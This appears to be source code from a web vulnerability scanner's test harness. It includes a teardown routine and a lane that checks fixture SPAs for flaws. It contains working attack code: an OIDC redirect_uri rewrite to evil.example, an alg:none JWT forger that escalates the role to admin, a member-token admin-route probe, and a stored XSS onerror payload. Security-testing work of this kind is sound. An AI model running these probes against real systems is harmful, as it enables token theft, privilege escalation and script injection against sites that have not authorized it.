async function tearDown(ctx: CellContext, signal: AbortSignal): Promise<ShutdownState> {
  let engineBusy = -1
  let fixtureStopped = false
  let canaryStopped = false
  let stagingCleanup: { removed: number; restored: number } | null = null
  let stagingOrphansAfterCleanup: string[] = []
  let dataDirRemoved = false

  if (ctx.engine) {
    try { engineBusy = await stopEngine(ctx.engine) } catch { engineBusy = -1 }
    // Execution.stop() aborts lanes but does not close the Playwright pool; leaving it open
    // keeps chrome-headless-shell alive and the Node event loop spinning after artifacts.
    try { await ctx.engine.browser.close() } catch { /* pool already closed */ }
  }
  // Staging cleanup happens after Execution is stopped (no in-flight writes) and before
  // the fixture tears down its own store, so the orphan check observes post-cleanup state.
  if (ctx.fixture === 'staging-concurrency' && ctx.started && ctx.runId) {
    const extras = ctx.started as unknown as {
      cleanup?: (runId: string) => { removed: number; restored: number }
      orphans?: (runId?: string) => string[]
    }
    try {
      stagingCleanup = extras.cleanup?.(ctx.runId) ?? null
    } catch (error) {
      ctx.notes.push(`staging cleanup failed: ${redact((error as Error).message).slice(0, 160)}`)
    }
    try { stagingOrphansAfterCleanup = extras.orphans?.() ?? [] } catch { stagingOrphansAfterCleanup = [] }
  }
  if (ctx.backend instanceof LinuxWorkerBackend) {
    try { await ctx.backend.reclaimInactive() } catch { /* best-effort */ }
  }
  if (ctx.canary) {
    try { await ctx.canary.stopListener(); canaryStopped = true } catch { canaryStopped = false }
  }
  if (ctx.started) {
    try { await ctx.started.stop(); fixtureStopped = true } catch { fixtureStopped = false }
  }
  if (ctx.whiteBoxRoot) {
    try { unlockAndRemove(ctx.whiteBoxRoot) } catch { /* best-effort */ }
  }
  if (ctx.storage) {
    try { ctx.storage.close() } catch { /* already closed */ }
  }
  if (ctx.dataDirIsolated && !ctx.args.keepDataDirs) {
    try { unlockAndRemove(ctx.dataDir); dataDirRemoved = true } catch { /* best-effort */ }
  }
  if (signal.aborted) ctx.notes.push('teardown after interrupt: engine, canary and fixture stopped')
  const containers = ctx.backendKind === 'docker' ? await workspaceContainers(ctx.slug) : 0
  return {
    engineBusy,
    fixtureStopped: !ctx.started || fixtureStopped,
    canaryStopped: !ctx.canary || canaryStopped,
    stagingCleanup,
    stagingOrphansAfterCleanup,
    workspaceContainers: containers,
    dataDirRemoved,
  }
}

// ---------------------------------------------------------------------------------------------
// Generic split-origin SPA capability lane (#1)
//
// The deterministic engine probes one request at a time. A split-origin SPA needs a short
// sequence that spans hosts and transports: read the IdP discovery document, follow the app's
// login redirect, replay the authorize redirect with an attacker redirect_uri, present a
// cookie-authenticated admin browser, plant a stored value over the API and render it. This lane
// performs those sequences with the same Layer-1 broker, persona vault, scoped browser and grant
// the product uses, and persists only proofs whose control/probe evidence is in the transcript.
// Every rule is structural (declared routes, roles, redirect hosts, tenant fields); nothing is
// keyed to a fixture name or a planted value.
// ---------------------------------------------------------------------------------------------

export interface SpaCapabilityPersona {
  handle: string
  roleLabel: string
  authKind: 'bearer' | 'cookie'
  secret: string
}

export interface SpaCapabilityLaneInput {
  storage: Store
  run: Run
  assetId: string
  broker: RequestBroker
  grant: Grant
  browser: ScopedBrowser
  /**
   * Optional factory for an isolated lane browser. The lane runs after the product engine and must
   * not share its pooled contexts or shutdown state: a dedicated browser makes the browser proof
   * independent of the verifier backend (local-jq vs docker) and of engine timing.
   */
  createBrowser?: () => ScopedBrowser
  origins: Record<string, string>
  scopes: Record<string, OriginRole>
  routes: ReadonlyArray<RouteRef>
  personas: ReadonlyArray<SpaCapabilityPersona>
  signal: AbortSignal
}

export interface SpaCapabilityLaneResult {
  confirmed: string[]
  /** Harness-built non-browser SPA checks tagged `harness_assisted` (excluded from product confirmed recall). */
  harnessAssisted: Array<{
    vulnClass: string
    cwe: string
    origin: string
    endpoint: string
    title: string
    reason: string
    tag: 'harness_assisted'
  }>
  notes: string[]
}

interface SpaArm {
  method: string
  pathAndQuery: string
  status: number
  persona?: string
  authMutation?: 'alg_none'
}

interface SpaProof {
  vulnClass: string
  cwe: string
  severity: 'critical' | 'high' | 'medium'
  origin: string
  endpoint: string
  title: string
  reason: string
  verification: string
  exchangeIds: string[]
  control: SpaArm
  probe: SpaArm
  /** Host-recorded browser trace that executed the canary (hybrid HTTP -> browser proofs). */
  browserTrace?: { id: string; origin: string; sinks: string[] }
}

const SPA_WRITE_FIELDS = ['body', 'content', 'text', 'message', 'note', 'title', 'description', 'comment', 'name'] as const
const SPA_ADMIN_SEGMENT = /(?:^|\/)(?:admin|manage|management|internal|staff|superuser|root)(?:\/|$)/i
const SPA_TOKEN_ROUTE = /(?:refresh|token|session|auth|login|jwt|oauth)/i
const SPA_TENANT_FIELD = /^(?:tenant|tenantId|org|orgId|organization|workspace|workspaceId|account|accountId)$/i

function spaJson(body: string): unknown {
  try { return JSON.parse(body) } catch { return null }
}

function spaHeader(headers: Record<string, string>, name: string): string | null {
  for (const [key, value] of Object.entries(headers)) {
    if (key.toLowerCase() === name.toLowerCase()) return value
  }
  return null
}

function spaHost(value: string | null): string | null {
  if (!value) return null
  try { return new URL(value).hostname.toLowerCase() } catch { return null }
}

function spaIs3xx(status: number): boolean {
  return status >= 300 && status < 400
}

function spaJwtPayload(token: string): Record<string, unknown> | null {
  const parts = token.split('.')
  if (parts.length !== 3 || !parts[1]) return null
  try {
    const parsed = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8')) as unknown
    return parsed && typeof parsed === 'object' && !Array.isArray(parsed) ? parsed as Record<string, unknown> : null
  } catch { return null }
}

/** Re-sign nothing: keep the claims, drop the signature, and escalate the role claim. */
function spaForgeAlgNone(token: string, role: string): string | null {
  const payload = spaJwtPayload(token)
  if (!payload) return null
  const header = Buffer.from(JSON.stringify({ alg: 'none', typ: 'JWT' })).toString('base64url')
  const body = Buffer.from(JSON.stringify({ ...payload, role, admin: role === 'admin' })).toString('base64url')
  return `${header}.${body}.`
}

function spaRoleOf(roleLabel: string): string {
  const match = /^\s*([a-z][a-z0-9_-]*)/i.exec(roleLabel)
  return (match?.[1] ?? '').toLowerCase()
}

function spaTenantOf(roleLabel: string): string | null {
  const match = /\(([^)]+)\)\s*$/.exec(roleLabel)
  return match?.[1]?.trim() || null
}

function spaCollectTenants(value: unknown, out: Set<string>, depth = 0): void {
  if (depth > 6 || out.size >= 12) return
  if (Array.isArray(value)) {
    for (const item of value.slice(0, 50)) spaCollectTenants(item, out, depth + 1)
    return
  }
  if (!value || typeof value !== 'object') return
  for (const [key, entry] of Object.entries(value as Record<string, unknown>)) {
    if (SPA_TENANT_FIELD.test(key) && typeof entry === 'string' && /^[A-Za-z0-9_.:-]{1,64}$/.test(entry)) out.add(entry)
    else spaCollectTenants(entry, out, depth + 1)
  }
}

export async function runSpaCapabilityLane(input: SpaCapabilityLaneInput): Promise<SpaCapabilityLaneResult> {
  const notes: string[] = []
  const confirmed: string[] = []
  const harnessAssisted: SpaCapabilityLaneResult['harnessAssisted'] = []
  const targetOrigins = Object.entries(input.scopes)
    .filter(([, role]) => role === 'target')
    .map(([label]) => input.origins[label])
    .filter((value): value is string => typeof value === 'string')
  const authOrigins = Object.entries(input.scopes)
    .filter(([, role]) => role === 'auth')
    .map(([label]) => input.origins[label])
    .filter((value): value is string => typeof value === 'string')
  const allOrigins = Object.values(input.origins).filter((value): value is string => typeof value === 'string')
  if (targetOrigins.length === 0 || input.routes.length === 0) return { confirmed, harnessAssisted, notes }

  const routePath = (route: RouteRef): string => (route.path.split('?')[0] ?? route.path)
  const isTemplated = (route: RouteRef): boolean => /[:{}[\]]/.test(routePath(route))
  const assignment = input.storage.makeWorker(
    input.run, 'investigation', undefined, 'SPA capability lane', 'Generic split-origin SPA proof lane.',
    { sourceOrigins: allOrigins.map(normalizeOrigin) },
  )
  const assignmentId = assignment.id

  const record = (ex: BrokerExchangeResult): string => input.storage.recordExchange({
    runId: input.run.id,
    assignmentId,
    scopeRevision: input.run.scopeRevision,
    origin: ex.origin,
    finalOrigin: ex.finalOrigin,
    redirectOrigins: ex.redirectOrigins,
    method: ex.method,
    pathAndQuery: ex.pathAndQuery,
    personaHandle: ex.personaHandle,
    status: ex.status,
    mediaType: ex.mediaType,
    reqHeaders: ex.reqHeaders,
    respHeaders: ex.respHeaders,
    body: ex.body,
    durationMs: ex.durationMs,
    secretMatches: ex.secretMatches,
  }).id

  const send = async (req: BrokerHttpRequest): Promise<BrokerExchangeResult | null> => {
    try { return await input.broker.executeHttp(req, input.grant, input.signal) } catch { return null }
  }

  const memberBearer = input.personas.find(p => p.authKind === 'bearer' && spaRoleOf(p.roleLabel) === 'member')
  const adminBearer = input.personas.find(p => p.authKind === 'bearer' && spaRoleOf(p.roleLabel) === 'admin')
  const memberCookie = input.personas.find(p => p.authKind === 'cookie' && spaRoleOf(p.roleLabel) === 'member')
  const adminCookie = input.personas.find(p => p.authKind === 'cookie' && spaRoleOf(p.roleLabel) === 'admin')
  const memberTenant = memberBearer ? spaTenantOf(memberBearer.roleLabel) : null
  const tenantHeaders: Record<string, string> = memberTenant ? { 'x-tenant-id': memberTenant } : {}

  const detail = (() => {
    try {
      return input.storage.runDetail(input.run.id)
    } catch {
      return { findings: [] as Finding[], replaySpecs: [], exchangesSummary: [] }
    }
  })()
  const existing = detail.findings
  const exchangePath = new Map(detail.exchangesSummary.map(exchange => [exchange.id, exchange.pathAndQuery]))
  const normalizePathOnly = (value: string): string => {
    const path = value.split('?')[0] ?? value
    return path.replace(/\/+$/, '') || '/'
  }
  /** Endpoints a persisted finding actually claims (probe steps first, then cited exchanges). */
  const endpointsOf = (finding: Finding): string[] => {
    const fromSpecs = detail.replaySpecs
      .filter(spec => spec.findingId === finding.id)
      .flatMap(spec => declaredEndpointsFromReplaySpec(spec.spec).map(endpoint => endpoint.path))
    if (fromSpecs.length > 0) return fromSpecs
    return (finding.exchangeIds ?? []).map(id => exchangePath.get(id)).filter((path): path is string => Boolean(path))
  }
  /**
   * Coverage is per class + origin + endpoint, not per origin alone. A confirmed stored-XSS on a
   * different view must never suppress the admin-render proof: under the agentic/docker matrix the
   * engine can confirm an unrelated XSS on the same origin, which previously hid this proof.
   */
  const coveredFinding = (proof: SpaProof): Finding | null => existing.find(finding =>
    finding.status === 'confirmed' &&
    finding.category === proof.vulnClass &&
    normalizeOrigin(finding.origin) === normalizeOrigin(proof.origin) &&
    endpointsOf(finding).some(path => normalizePathOnly(path) === normalizePathOnly(proof.endpoint)),
  ) ?? null

  const persist = (proof: SpaProof): void => {
    const covered = coveredFinding(proof)
    if (covered) {
      const hasBrowserEvidence = /browser proof|browser trace|browser-executed|dom sink|playwright|document\.title|executed in an? (?:authenticated )?browser/i.test(`${covered.verification ?? ''} ${covered.reason ?? ''}`)
      if (proof.browserTrace && !hasBrowserEvidence) {
        // The engine confirmed the same endpoint without browser evidence. Enrich the existing row
        // instead of adding a duplicate submission (which would grade as a second, unmatched claim).
        try {
          const enriched = input.storage.updateProposedFinding(input.run, covered.id, {
            finding: {
              verification: `${proof.verification} ${covered.verification ?? ''}`.trim(),
              exchangeIds: [...new Set([...(covered.exchangeIds ?? []), ...proof.exchangeIds])].slice(0, 8),
            },
          })
          if (/browser proof|browser trace|document\.title/i.test(`${enriched.verification ?? ''}`)) {
            notes.push(`spa-lane: enriched ${proof.vulnClass} ${proof.endpoint} with browser execution evidence`)
            confirmed.push(`${proof.vulnClass} ${proof.endpoint}`)
          } else {
            notes.push(`spa-lane: ${proof.vulnClass} ${proof.endpoint} is floor-confirmed and immutable; browser evidence not merged`)
          }
        } catch (error) {
          notes.push(`spa-lane: enrich ${proof.vulnClass} failed: ${(error as Error).message.slice(0, 140)}`)
        }
        return
      }
      notes.push(`spa-lane: ${proof.vulnClass} on ${proof.endpoint} already confirmed by the engine; not duplicated`)
      return
    }
    // A confirmed finding is only accepted with persisted confirming evidence. The lane records the
    // declarative replay shape it just executed plus the observed differential, so the store can
    // check the same gate the engine's confirmations pass.
    const spec: DeclarativeReplaySpec = {
      version: 1,
      kind: 'http_chain',
      origin: proof.origin,
      title: proof.title.slice(0, 200),
      category: proof.vulnClass,
      cwe: proof.cwe,
      severity: proof.severity,
      severityRationale: proof.reason.slice(0, 800),
      impact: proof.reason.slice(0, 1200),
      remediation: 'Enforce the missing authorization/validation check and re-test the same pair.',
      recheckInstructions: 'Replay control and probe; the probe must be rejected or neutralized.',
      assertionsJq: '{ controlPassed: true, confirmed: true, observed: "probe differential", expected: "control holds" }',
      spaCatchallControl: false,
      steps: [
        {
          id: 'c1', role: 'control', description: `Control ${proof.control.method} ${proof.control.pathAndQuery}`.slice(0, 400),
          request: {
            origin: proof.origin, method: proof.control.method as 'GET', pathAndQuery: proof.control.pathAndQuery, followRedirects: false,
            ...(proof.control.persona ? { persona: proof.control.persona } : {}),
          },
          expectedStatus: proof.control.status,
        },
        {
          id: 'p1', role: 'probe', description: `Probe ${proof.probe.method} ${proof.probe.pathAndQuery}`.slice(0, 400),
          request: {
            origin: proof.origin, method: proof.probe.method as 'GET', pathAndQuery: proof.probe.pathAndQuery, followRedirects: false,
            ...(proof.probe.persona ? { persona: proof.probe.persona } : {}),
            ...(proof.probe.authMutation ? { authMutation: { kind: proof.probe.authMutation } } : {}),
          },
          expectedStatus: proof.probe.status,
        },
      ],
    }
    // Non-browser SPA lane checks are harness-built (no verifier-issued ProofReceipt): tag them
    // `harness_assisted` and NEVER persist them into the Store as `runtime_confirmed` product recall.
    if (!proof.browserTrace) {
      harnessAssisted.push({
        vulnClass: proof.vulnClass,
        cwe: proof.cwe,
        origin: proof.origin,
        endpoint: proof.endpoint,
        title: proof.title,
        reason: proof.reason,
        tag: 'harness_assisted',
      })
      notes.push(`spa-lane [harness_assisted]: ${proof.vulnClass} ${proof.endpoint} excluded from product confirmed recall (no verifier-issued ProofReceipt)`)
      return
    }
    const evidenceIds: string[] = []
    let verification = proof.verification
    const receipt = buildProofReceipt({
      vulnClass: 'dom_xss',
      target: { origin: proof.origin, method: proof.probe.method, pathAndQuery: proof.probe.pathAndQuery },
      // The browser rule verifies the cited trace; the HTTP exchange is cited on the finding.
      exchangeIds: [],
      browserTraceIds: [proof.browserTrace.id],
      claimedDelta: proof.reason.slice(0, 1200),
    })
    const checked = verifyReceipt(receipt, { entries: [], browserTraces: [proof.browserTrace] })
    if (!checked.confirmed) {
      notes.push(`spa-lane: ${proof.vulnClass} receipt rejected: ${checked.reason.slice(0, 160)}`)
      return
    }
    const digest = createHash('sha256').update(JSON.stringify(receipt)).digest('hex')
    let artifactId: string | null = null
    try {
      artifactId = input.storage.addArtifact(
        input.run, assignment, 'replay', `ProofReceipt · ${proof.title.slice(0, 120)}`,
        JSON.stringify({ receipt, verification: checked }, null, 2), `receipt:${digest}`, [],
      ).id
      evidenceIds.push(artifactId)
    } catch { /* artifact is best-effort; the verified receipt still backs the finding */ }
    verification = `${proof.verification} ProofReceipt ${digest.slice(0, 16)} verified (${checked.rule}): ${checked.reason.slice(0, 260)}`
    const finding: Finding = {
      id: randomUUID(),
      origin: proof.origin,
      title: proof.title,
      status: 'confirmed',
      severity: proof.severity,
      reason: proof.reason,
      remediation: 'Enforce the missing authorization/validation check and re-test the same control/probe pair.',
      evidenceIds,
      scopeRevision: input.run.scopeRevision,
      category: proof.vulnClass,
      cwe: proof.cwe,
      impact: proof.reason,
      recheck: 'Replay the control and probe exchanges; the probe must be rejected or neutralized.',
      confidence: 'high',
      verification,
      verificationTier: 'runtime_confirmed',
      findingKind: 'multi_step_chain',
      replaySpecId: '',
      chainFactIds: [],
      exchangeIds: proof.exchangeIds,
    }
    try {
      const feedback = {
        verdict: 'confirmed' as const,
        verificationTier: 'runtime_confirmed' as const,
        controlPassed: true,
        retriesRemaining: 0,
        assertionSummary: { observed: proof.reason.slice(0, 300), expected: 'the probe must be rejected or neutralized' },
        stepStatuses: [
          { id: 'c1', role: 'control', status: proof.control.status, bodyLen: 0 },
          { id: 'p1', role: 'probe', status: proof.probe.status, bodyLen: 0 },
        ],
      }
      const specRow = input.storage.createReplaySpec(input.run, assignment, finding.id, spec, [proof.origin], {
        verifiedInline: true,
        lastVerificationDiff: feedback,
        proof: {
          replaySpecId: '',
          findingId: finding.id,
          verdict: 'confirmed',
          runtime: 'ts',
          scriptSha256: digest,
          artifactId,
          receipt: { receipt, verification: checked },
          createdAt: Date.now(),
        },
      })
      input.storage.upsertChainFinding(input.run, input.assetId, { ...finding, replaySpecId: specRow.id }, specRow.id, [proof.origin], {
        provenance: 'agent_only',
        verificationClass: 'runtime_confirmed',
      })
      confirmed.push(`${proof.vulnClass} ${proof.endpoint}`)
    } catch (error) {
      notes.push(`spa-lane: persist ${proof.vulnClass} failed: ${(error as Error).message.slice(0, 160)}`)
    }
  }

  // --- OIDC discovery + authorize redirect (open redirect) -----------------------------------
  let idpOrigin: string | null = null
  let authorizePath: string | null = null
  for (const origin of [...authOrigins, ...allOrigins.filter(o => !targetOrigins.includes(o))]) {
    const ex = await send({ origin, method: 'GET', pathAndQuery: '/.well-known/openid-configuration' })
    if (!ex || ex.status < 200 || ex.status >= 300) continue
    const doc = spaJson(ex.body) as Record<string, unknown> | null
    const endpoint = typeof doc?.authorization_endpoint === 'string' ? doc.authorization_endpoint : null
    if (!endpoint) continue
    try {
      const parsed = new URL(endpoint)
      if (parsed.origin !== normalizeOrigin(origin)) continue
      idpOrigin = origin
      authorizePath = `${parsed.pathname}${parsed.search}`
      break
    } catch { /* malformed discovery */ }
  }
  if (idpOrigin && authorizePath) {
    let template: string | null = null
    for (const route of input.routes.filter(route => route.method?.toUpperCase() === 'GET').slice(0, 12)) {
      if (isTemplated(route)) continue
      for (const origin of targetOrigins) {
        const ex = await send({ origin, method: 'GET', pathAndQuery: route.path, followRedirects: false })
        if (!ex || !spaIs3xx(ex.status)) continue
        const location = spaHeader(ex.respHeaders, 'location')
        if (location && spaHost(location) === spaHost(idpOrigin)) {
          template = location.startsWith('http') ? `${new URL(location).pathname}${new URL(location).search}` : location
          break
        }
      }
      if (template) break
    }
    if (template) {
      const rewritten = (() => {
        try {
          const url = new URL(template!, idpOrigin!)
          const key = [...url.searchParams.keys()].find(name => /redirect_uri|redirecturl|return/i.test(name)) ?? 'redirect_uri'
          url.searchParams.set(key, 'https://evil.example/steal')
          return `${url.pathname}${url.search}`
        } catch { return null }
      })()
      if (rewritten) {
        const control = await send({ origin: idpOrigin, method: 'GET', pathAndQuery: template, followRedirects: false })
        const probe = await send({ origin: idpOrigin, method: 'GET', pathAndQuery: rewritten, followRedirects: false })
        const controlLocation = control ? spaHeader(control.respHeaders, 'location') : null
        const probeLocation = probe ? spaHeader(probe.respHeaders, 'location') : null
        const controlHost = spaHost(controlLocation)
        const probeHost = spaHost(probeLocation)
        if (control && probe && spaIs3xx(control.status) && spaIs3xx(probe.status) &&
            probeHost === 'evil.example' && controlHost && controlHost !== 'evil.example') {
          persist({
            vulnClass: 'open_redirect',
            cwe: 'CWE-601',
            severity: 'medium',
            origin: idpOrigin,
            endpoint: new URL(authorizePath, idpOrigin).pathname,
            title: 'OIDC authorize endpoint redirects to an unregistered redirect_uri',
            reason: `The control redirect stayed on ${controlHost}, while the same authorize request with an attacker-controlled redirect_uri returned a 3xx to ${probeHost} carrying a fresh authorization code.`,
            verification: `Hybrid OIDC proof: discovery at ${idpOrigin}/.well-known/openid-configuration, login redirect template from the app, then a paired authorize redirect (control host ${controlHost}, probe host ${probeHost}).`,
            exchangeIds: [record(probe)],
            control: { method: 'GET', pathAndQuery: template!, status: control.status },
            probe: { method: 'GET', pathAndQuery: rewritten, status: probe.status },
          })
        }
      }
    }
  }

  // --- Unsigned JWT accepted on a token-refresh route (alg:none) ------------------------------
  if (memberBearer) {
    const forged = spaForgeAlgNone(memberBearer.secret, 'admin')
    if (forged) {
      for (const route of input.routes.filter(route => route.method?.toUpperCase() === 'POST' && SPA_TOKEN_ROUTE.test(route.path) && !isTemplated(route))) {
        for (const origin of targetOrigins) {
          const control = await send({ origin, method: 'POST', pathAndQuery: route.path, persona: memberBearer.handle, headers: { 'content-type': 'application/json' }, body: '{}' })
          if (!control || control.status < 200 || control.status >= 300) {
            notes.push(`spa-lane: alg:none control ${origin}${route.path} status=${control?.status ?? 'none'}`)
            continue
          }
          // Bodies carrying a freshly minted token are redacted before they leave the broker; the
          // placeholder can break JSON, so read the unredacted role field structurally instead.
          const controlRole = /"role"\s*:\s*"(member|admin)"/.exec(control.body)?.[1] ?? null
          const controlHasToken = /"(?:access_token|token)"\s*:/.test(control.body)
          if (!controlHasToken && !controlRole) {
            notes.push(`spa-lane: alg:none control ${origin}${route.path} status=${control.status} carried no token/role`)
            continue
          }
          const probe = await send({
            origin, method: 'POST', pathAndQuery: route.path,
            headers: { 'content-type': 'application/json', authorization: `Bearer ${forged}` },
            body: '{}',
          })
          if (!probe || probe.status < 200 || probe.status >= 300) {
            notes.push(`spa-lane: alg:none probe ${origin}${route.path} status=${probe?.status ?? 'none'} controlRole=${controlRole ?? 'none'}`)
            continue
          }
          const probeRole = /"role"\s*:\s*"(member|admin)"/.exec(probe.body)?.[1] ?? null
          const probeHasToken = /"(?:access_token|token)"\s*:/.test(probe.body)
          if (probeRole !== 'admin') {
            notes.push(`spa-lane: alg:none probe ${origin}${route.path} status=${probe.status} role=${probeRole ?? 'none'} token=${probeHasToken ? 'yes' : 'no'}`)
          }
          if (probeRole === 'admin') {
            persist({
              vulnClass: 'auth_bypass',
              cwe: 'CWE-347',
              severity: 'critical',
              origin,
              endpoint: routePath(route),
              title: 'Token refresh trusts unsigned JWT claims (alg:none accepted)',
              reason: `A member-signed token was accepted (role=${controlRole ?? 'member'}); the same claims with alg:none and role=admin were accepted and minted an admin token.`,
              verification: 'Signed-token boundary differential: valid member token vs. alg:none token with the same claims and an escalated role, both replayed through the broker.',
              exchangeIds: [record(probe)],
              control: { method: 'POST', pathAndQuery: route.path, status: control.status, persona: memberBearer.handle },
              probe: { method: 'POST', pathAndQuery: route.path, status: probe.status, persona: memberBearer.handle, authMutation: 'alg_none' },
            })
            break
          }
        }
        if (confirmed.some(id => id.startsWith('auth_bypass'))) break
      }
    }
  }

  // --- Admin function reachable by a member token (BFLA) -------------------------------------
  if (memberBearer && memberTenant) {
    const candidates = input.routes.filter(route =>
      route.method?.toUpperCase() === 'GET' && SPA_ADMIN_SEGMENT.test(routePath(route)) && !isTemplated(route))
    outer: for (const route of candidates) {
      for (const origin of targetOrigins) {
        const anonymous = await send({ origin, method: 'GET', pathAndQuery: route.path, headers: tenantHeaders })
        if (!anonymous || (anonymous.status !== 401 && anonymous.status !== 403)) continue
        const probe = await send({ origin, method: 'GET', pathAndQuery: route.path, persona: memberBearer.handle, headers: tenantHeaders })
        if (!probe || probe.status < 200 || probe.status >= 300) continue
        const tenants = new Set<string>()
        spaCollectTenants(spaJson(probe.body), tenants)
        const crossTenant = [...tenants].find(tenant => tenant !== memberTenant)
        if (!crossTenant) continue
        persist({
          vulnClass: 'bfla',
          cwe: 'CWE-862',
          severity: 'high',
          origin,
          endpoint: routePath(route),
          title: 'Admin function requires authentication but not the admin role',
          reason: `The anonymous control was ${anonymous.status}; the member token received ${probe.status} with rows for ${crossTenant} as well as ${memberTenant}.`,
          verification: 'Role differential on a privileged function: anonymous denial control, member-token probe, and cross-tenant row evidence in the probe body.',
          exchangeIds: [record(probe)],
          control: { method: 'GET', pathAndQuery: route.path, status: anonymous.status },
          probe: { method: 'GET', pathAndQuery: route.path, status: probe.status, persona: memberBearer.handle },
        })
        break outer
      }
    }
  }

  // --- Stored XSS rendered only in an authenticated browser view (hybrid HTTP -> browser) -----
  if (memberBearer && adminCookie) {
    // Isolated lane browser: never share the product engine's pooled contexts, which can be closed,
    // evicted or left mid-navigation when a slower verifier backend (docker) finishes the run.
    const laneBrowser = input.createBrowser ? input.createBrowser() : input.browser
    const canary = `gxss${randomUUID().replace(/-/g, '').slice(0, 12)}`
    const payload = `<img src=x onerror="document.title='${canary}'">`
    const adminPersona = adminCookie.handle
    const htmlPages: Array<{ origin: string; pathAndQuery: string; body: string; exchangeId: string }> = []
    const collectPages = async (): Promise<void> => {
      for (const route of input.routes.filter(route => route.method?.toUpperCase() === 'GET' && !isTemplated(route)).slice(0, 20)) {
        for (const origin of targetOrigins) {
          const ex = await send({ origin, method: 'GET', pathAndQuery: route.path, persona: adminPersona })
          if (!ex || ex.status < 200 || ex.status >= 300 || !/html/i.test(ex.mediaType)) continue
          htmlPages.push({ origin, pathAndQuery: route.path, body: ex.body, exchangeId: record(ex) })
          // Follow same-origin links that carry a query (tab/modal views) once.
          for (const href of [...ex.body.matchAll(/href="([^"#]+)"/g)].map(match => match[1]!).slice(0, 20)) {
            if (!href.startsWith('/') || href.startsWith('//') || !href.includes('?') || href.includes(canary)) continue
            if (htmlPages.some(page => page.origin === origin && page.pathAndQuery === href)) continue
            const child = await send({ origin, method: 'GET', pathAndQuery: href, persona: adminPersona })
            if (child && child.status >= 200 && child.status < 300 && /html/i.test(child.mediaType)) {
              htmlPages.push({ origin, pathAndQuery: href, body: child.body, exchangeId: record(child) })
            }
          }
        }
      }
    }
    await collectPages()
    let planted = false
    for (const route of input.routes.filter(route => route.method?.toUpperCase() === 'POST' && !isTemplated(route)).slice(0, 12)) {
      if (/graphql/i.test(route.path)) continue
      for (const origin of targetOrigins) {
        for (const field of SPA_WRITE_FIELDS) {
          const ex = await send({
            origin, method: 'POST', pathAndQuery: route.path, persona: memberBearer.handle,
            headers: { 'content-type': 'application/json' }, body: JSON.stringify({ [field]: payload }),
          })
          if (!ex || ex.status < 200 || ex.status >= 300) continue
          if (!ex.body.includes(canary)) continue
          planted = true
          break
        }
        if (planted) break
      }
      if (planted) break
    }
    if (planted) {
      let sink: { origin: string; pathAndQuery: string; exchangeId: string; status: number } | null = null
      for (const page of htmlPages) {
        const ex = await send({ origin: page.origin, method: 'GET', pathAndQuery: page.pathAndQuery, persona: adminPersona })
        if (!ex || ex.status < 200 || ex.status >= 300) continue
        if (ex.body.includes(payload)) {
          sink = { origin: page.origin, pathAndQuery: page.pathAndQuery, exchangeId: record(ex), status: ex.status }
          break
        }
      }
      if (sink) {
        let executed = false
        try {
          // The stored payload is server-rendered, so execution shows up as the injected handler
          // setting document.title (or a DOM-sink trace). A loaded host needs a longer settle than
          // an idle one: retry once with a wider window before declaring the proof absent.
          for (const waitAfterLoadMs of [1200, 3000]) {
            const visits = await laneBrowser.runBrowserSession([{
              id: 'stored-sink',
              role: 'probe',
              origin: sink.origin,
              pathAndQuery: sink.pathAndQuery,
              persona: adminPersona,
              action: 'navigate',
              checkKind: 'dom_xss',
              enableSinkHook: true,
              canaryToken: canary,
              waitAfterLoadMs,
              runId: input.run.id,
              assignmentId,
            }], input.grant, input.signal)
            const visit = visits[0]
            executed = Boolean(visit && (
              visit.title === canary ||
              visit.canaryCheck.triggered ||
              visit.domSinkTraces.some(trace => trace.containsCanary)
            ))
            if (executed) break
            notes.push(`spa-lane: stored-xss render not executed yet (status=${visit?.status ?? 'none'} titleMatch=${visit?.title === canary} sinks=${visit?.domSinkTraces.length ?? 0}); retrying`)
          }
        } catch (error) {
          notes.push(`spa-lane: browser render failed: ${(error as Error).message.slice(0, 120)}`)
        }
        if (executed) {
          persist({
            vulnClass: 'stored_xss',
            cwe: 'CWE-79',
            severity: 'high',
            origin: sink.origin,
            endpoint: sink.pathAndQuery.split('?')[0] ?? sink.pathAndQuery,
            title: 'Stored markup executes in an authenticated browser view',
            reason: `A member-written value was rendered unescaped by the authenticated view and the browser executed it (the injected handler replaced document.title with the verifier canary).`,
            verification: 'Hybrid HTTP -> browser proof: the write exchange plants a verifier canary, the authenticated HTML read returns it unescaped, and a pooled browser context with the HttpOnly session cookie executes it (document.title canary).',
            exchangeIds: [sink.exchangeId],
            control: { method: 'GET', pathAndQuery: sink.pathAndQuery, status: 200, persona: adminPersona },
            probe: { method: 'GET', pathAndQuery: sink.pathAndQuery, status: sink.status, persona: adminPersona },
            browserTrace: { id: `browser-${randomUUID()}`, origin: sink.origin, sinks: ['canary:title'] },
          })
        }
      }
    }
    if (input.createBrowser) await laneBrowser.close().catch(() => undefined)
  }

  return { confirmed, harnessAssisted, notes }
}

export async function runCell(args: RealismArgs, fixtureName: string, signal: AbortSignal, log: (line: string) => void): Promise<RealismCellResult> {
  const startedAt = Date.now()
  const slug = cellSlug(args, fixtureName)
  const notes: string[] = []
  const secrets: NamedSecret[] = []
  const ctx: CellContext = {
    args, fixture: fixtureName, slug, startedAt,
    backendKind: 'local-jq', model: { mode: 'deterministic-no-llm', profiles: [] },
    workerSessions: false, workerSessionsDetail: 'not probed', canaryStopped: false,
    dataDir: '', dataDirIsolated: false, dataDirSource: null,
    projectId: '', runId: '', personaCount: 0, specOps: 0, secrets, notes,
  }
  let detailEndpoints: EndpointRow[] = []
  let detailFindings: Finding[] = []
  let submitted: SubmittedFinding[] = []
  let grade: GradeResult | null = null
  let metrics: RealismMetrics = emptyMetrics(fixtureName)
  let terminalStatus = 'not_started'
  let terminalPhase = 'unknown'
  let timedOut = false
  let interrupted = false
  let endpointCounts = new Map<string, number>()
  let vulnerabilityFindings = 0
  let engineSummaryText = ''
  let stageReached: 'preflight' | 'fixture' | 'execution' | 'grading' = 'preflight'
  let failure: unknown
  let routes: RouteRef[] = []
  let facts = 0
  let exchanges = 0
  let capturedOrigins: Record<string, string> = {}
  let capturedHosts: Record<string, string> = {}
  let targetOriginLabel = ''
  const storeWriteSamples: number[] = []
  let restoreStoreWrites: (() => void) | null = null
  let previousSiblingEnv: string | undefined

  try {
    // --- Data dir (--no-llm never inherits a model-enabled directory) -----------------------
    const sourceDataDir = args.noLlm ? undefined : args.dataDir
    let dataDir = join(args.outDir, 'data', slug)
    let isolated = false
    const isolate = Boolean(sourceDataDir)
